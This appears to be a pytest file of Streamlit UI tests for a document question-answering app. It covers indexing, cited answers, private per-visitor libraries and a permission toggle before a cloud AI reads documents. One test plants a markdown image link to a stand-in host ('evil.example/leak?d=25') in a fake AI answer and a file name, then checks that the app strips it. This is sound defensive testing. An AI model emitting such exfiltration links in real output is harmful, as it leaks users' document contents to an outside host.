"""UI tests with Streamlit's AppTest. Uses a fake LLM and a temporary database,
so they don't need Ollama and never touch ./chroma_db."""

from pathlib import Path

import pytest
import streamlit as st
from streamlit.testing.v1 import AppTest

import config
from assistant import llm
from assistant.libraries import LIBRARIES

FIXTURES = Path(__file__).parent / "fixtures"
APP = str(Path(__file__).parent.parent / "app.py")


@pytest.fixture(autouse=True)
def isolated(tmp_path, monkeypatch):
    monkeypatch.setattr(config, "CHROMA_DIR", tmp_path / "db")
    monkeypatch.setattr(config, "UPLOAD_DIR", tmp_path / "uploads")
    monkeypatch.setattr(config, "SAMPLES_DIR", FIXTURES)
    monkeypatch.setattr(config, "SAVED_LIBRARY", True)   # most tests use the saved library; private ones switch it off
    monkeypatch.setattr(llm, "check_ready", lambda: None)
    monkeypatch.setattr(llm, "ollama_available", lambda: True)
    monkeypatch.setattr(llm, "chat", lambda system, user: "- Leave is 25 days [sample.docx, section: Leave Policy]")
    monkeypatch.setattr(llm, "chat_stream",
                        lambda system, user: iter(["Employees get 25 days ", "[sample.docx, section: Leave Policy]."]))
    st.cache_resource.clear()   # the cached VectorStore must pick up the temp CHROMA_DIR
    st.cache_data.clear()       # the cached model list must pick up the faked Ollama status
    yield
    st.cache_resource.clear()
    st.cache_data.clear()


@pytest.fixture
def fake_sent(monkeypatch) -> list[str]:
    """Records everything sent to the (fake) AI."""
    sent = []
    monkeypatch.setattr(llm, "chat", lambda system, user: sent.append(user) or "- Leave is 25 days [sample.docx, section: Leave Policy]")
    monkeypatch.setattr(llm, "chat_stream", lambda system, user: sent.append(user) or iter(["Employees get 25 days."]))
    return sent


def start() -> AppTest:
    return AppTest.from_file(APP, default_timeout=60).run()


def index_samples(at: AppTest) -> AppTest:
    next(b for b in at.sidebar.button if b.label == "Index samples/ and uploads/").click().run()
    return at


def allow(at: AppTest) -> AppTest:
    """Give the cloud AI permission to read the documents (the default model is a cloud one)."""
    at.sidebar.toggle(key="allow_ai").set_value(True).run()
    assert not at.exception
    return at


def test_empty_state_prompts_for_documents():
    at = start()
    assert not at.exception
    assert "No documents yet" in at.sidebar.caption[0].value
    assert at.chat_input[0].disabled


def test_index_samples_lists_documents():
    at = index_samples(start())
    assert not at.exception
    assert "Indexed (6)" in [h.value for h in at.sidebar.subheader]


def test_chat_answer_with_cited_sources():
    at = allow(index_samples(start()))
    at.chat_input[0].set_value("How many leave days?").run()
    assert not at.exception
    assert "25 days" in at.chat_message[1].markdown[0].value
    # citations are escaped so a file name can't become a link; on screen the backslashes don't show
    assert any("[sample.docx, section: Leave Policy]** · ✅ cited" in m.value.replace("\\", "") for m in at.markdown)


def test_summarise_tab():
    at = allow(index_samples(start()))
    at.selectbox[0].select("sample.docx").run()
    next(b for b in at.button if b.label == "Summarise").click().run()
    assert not at.exception
    assert any("Leave is 25 days" in m.value for m in at.markdown)


def test_compare_tab():
    at = allow(index_samples(start()))
    at.multiselect[0].select("sample.docx").select("sample.md").run()
    next(b for b in at.button if b.label == "Compare").click().run()
    assert not at.exception
    assert any("### Sources" in m.value for m in at.markdown)


def test_delete_document():
    at = index_samples(start())
    next(b for b in at.sidebar.button if b.key == "del_sample.pdf").click().run()
    assert "Indexed (5)" in [h.value for h in at.sidebar.subheader]


def test_model_unavailable_is_shown(monkeypatch):
    def down():
        raise llm.LLMUnavailable("Ollama is not running. Start it with:  brew services start ollama")

    monkeypatch.setattr(llm, "check_ready", down)
    at = start()
    assert "brew services start ollama" in at.sidebar.error[0].value


def test_follow_up_shows_rewritten_search(monkeypatch):
    at = allow(index_samples(start()))
    at.chat_input[0].set_value("How many leave days?").run()
    monkeypatch.setattr(llm, "chat", lambda system, user: "How many leave days do managers get?")
    at.chat_input[0].set_value("And for managers?").run()
    assert not at.exception
    assert any("Searched for: How many leave days do managers get?" in c.value for c in at.caption)


def test_index_samples_reports_bad_files(tmp_path, monkeypatch):
    import shutil
    folder = tmp_path / "samples"
    shutil.copytree(FIXTURES, folder)
    (folder / "broken.docx").write_bytes(b"nope")
    monkeypatch.setattr(config, "SAMPLES_DIR", folder)
    at = index_samples(start())
    assert not at.exception
    assert any("broken.docx" in w.value for w in at.sidebar.warning)
    assert "Indexed (6)" in [h.value for h in at.sidebar.subheader]


def test_local_models_hidden_when_ollama_unreachable(monkeypatch):
    monkeypatch.setattr(llm, "ollama_available", lambda: False)
    at = start()
    assert not at.exception
    assert all("local" not in o for o in at.sidebar.selectbox[0].options)
    assert any("Ollama isn't running" in c.value for c in at.sidebar.caption)


@pytest.mark.parametrize("keys, shown", [
    ({"OPENROUTER_API_KEY"}, {"openrouter", "ollama"}),
    ({"OPENROUTER_API_KEY", "GROQ_API_KEY"}, {"openrouter", "groq", "ollama"}),
    (set(), {"openrouter", "groq", "ollama"}),   # no key at all: all stay, so choosing one explains how to add one
])
def test_cloud_models_appear_only_with_their_key(monkeypatch, keys, shown):
    for provider in config.PROVIDERS.values():
        if provider["key"] in keys:
            monkeypatch.setenv(provider["key"], "test-key")
        else:
            monkeypatch.delenv(provider["key"], raising=False)
    at = start()
    backends = {config.MODEL_CHOICES[label][0] for label in at.selectbox(key="model").options}
    assert backends == shown


def test_the_answer_names_a_stand_in_model(monkeypatch):
    monkeypatch.setattr(llm, "answered_by", lambda: "openai/gpt-oss-120b")
    at = allow(index_samples(start()))
    at.chat_input[0].set_value("What is the notice period?").run()
    assert any("Answered by openai/gpt-oss-120b" in c.value for c in at.caption)


# --- Private libraries (the hosted app) ---

TXT = (FIXTURES / "sample.txt").read_bytes()


def private(monkeypatch) -> None:
    monkeypatch.setattr(config, "SAVED_LIBRARY", False)


def upload(at: AppTest, name: str = "sample.txt", data: bytes = TXT) -> AppTest:
    at.sidebar.file_uploader[0].set_value([(name, data, "text/plain")]).run()
    assert not at.exception
    return at


def documents(at: AppTest) -> str:
    return next(h.value for h in at.sidebar.subheader if h.value.startswith("Indexed"))


def test_visitors_cannot_see_each_other_s_documents(monkeypatch):
    private(monkeypatch)
    alice, bob = upload(start()), start()
    assert documents(alice) == "Indexed (1)" and documents(bob) == "Indexed (0)"
    upload(bob, "other.txt", b"Bob's own notes about the budget.")
    alice.run()
    assert documents(alice) == "Indexed (1)" and documents(bob.run()) == "Indexed (1)"
    assert not any("other" in m.value for m in alice.sidebar.markdown)
    assert not config.UPLOAD_DIR.exists()                       # nothing was written to the server's disk


def test_private_libraries_have_no_folder_button(monkeypatch):
    private(monkeypatch)
    at = start()
    assert not any(b.label == "Index samples/ and uploads/" for b in at.sidebar.button)
    assert any("Private to you" in c.value for c in at.sidebar.caption)


def test_an_unused_library_is_deleted_and_the_visitor_told(monkeypatch):
    private(monkeypatch)
    alice = upload(start())
    name = alice.session_state["library"]
    LIBRARIES.make_idle(name)
    start()                                                       # any other visit clears unused libraries
    assert name not in LIBRARIES
    alice.run()
    assert documents(alice) == "Indexed (0)"
    assert any("were cleared" in i.value for i in alice.sidebar.info)


def test_names_and_answers_cannot_add_links_or_pictures(monkeypatch):
    private(monkeypatch)
    monkeypatch.setattr(llm, "chat_stream", lambda system, user: iter(
        ["Leave is 25 days ![x](https://evil.example/leak?d=25) ", "[click](https://evil.example)."]))
    at = allow(upload(start(), "[x](https://evil.example).txt"))
    assert not any("](https://evil" in m.value for m in at.sidebar.markdown)
    at.chat_input[0].set_value("How many leave days?").run()
    answer = at.chat_message[1].markdown[0].value
    assert "evil.example" not in answer and "Leave is 25 days" in answer and "click" in answer



# --- Permission before a cloud AI reads the documents ---

def test_cloud_ai_is_locked_until_permission_is_given(fake_sent):
    at = index_samples(start())
    assert at.chat_input[0].disabled
    assert any("Let the AI read these documents" in i.value for i in at.info)
    assert next(b for b in at.button if b.label == "Summarise").disabled
    assert fake_sent == []                                    # nothing reached the AI
    at = allow(at)
    assert not at.chat_input[0].disabled
    at.chat_input[0].set_value("How many leave days?").run()
    assert fake_sent                                          # now it may


def test_adding_a_file_turns_permission_off(monkeypatch):
    monkeypatch.setattr(config, "SAVED_LIBRARY", False)
    at = allow(upload(start()))
    assert not at.chat_input[0].disabled
    upload(at, "more.txt", b"Notes about the new office in Muscat.")
    assert not at.sidebar.toggle(key="allow_ai").value and at.chat_input[0].disabled
    assert any("because you added a file" in c.value for c in at.sidebar.caption)
    at = allow(at)
    at.sidebar.button(key="del_more.txt").click().run()     # removing a file doesn't need asking again
    assert at.sidebar.toggle(key="allow_ai").value


def test_the_local_model_needs_no_permission():
    at = index_samples(start())
    local = next(label for label, (backend, _) in config.MODEL_CHOICES.items() if backend == "ollama")
    at.sidebar.selectbox(key="model").select(local).run()
    assert not at.sidebar.toggle and not at.chat_input[0].disabled


# --- Spreadsheet calculations and the companion app ---

def test_a_spreadsheet_calculation_offers_the_data_analyst(monkeypatch, fake_sent):
    monkeypatch.setattr(config, "SAVED_LIBRARY", False)
    rows = "\n".join(f"ORD-{i:04d},{['UAE', 'KSA'][i % 2]},{100 + i}" for i in range(200))
    at = allow(upload(start(), "orders.csv", ("order_id,region,revenue\n" + rows).encode()))
    assert any("For totals, averages and trends" in c.value for c in at.sidebar.caption)
    at.chat_input[0].set_value("What was total revenue?").run()
    assert not at.exception
    assert "I can only read a few rows" in at.chat_message[1].markdown[0].value
    buttons = at.get("link_button")
    assert buttons and all(config.DATA_ANALYST_URL in str(b.proto) for b in buttons)
    assert fake_sent == []                                    # the AI wasn't asked to guess


def test_the_companion_app_is_linked():
    at = start()
    assert any(config.DATA_ANALYST_URL in c.value for c in at.sidebar.caption)
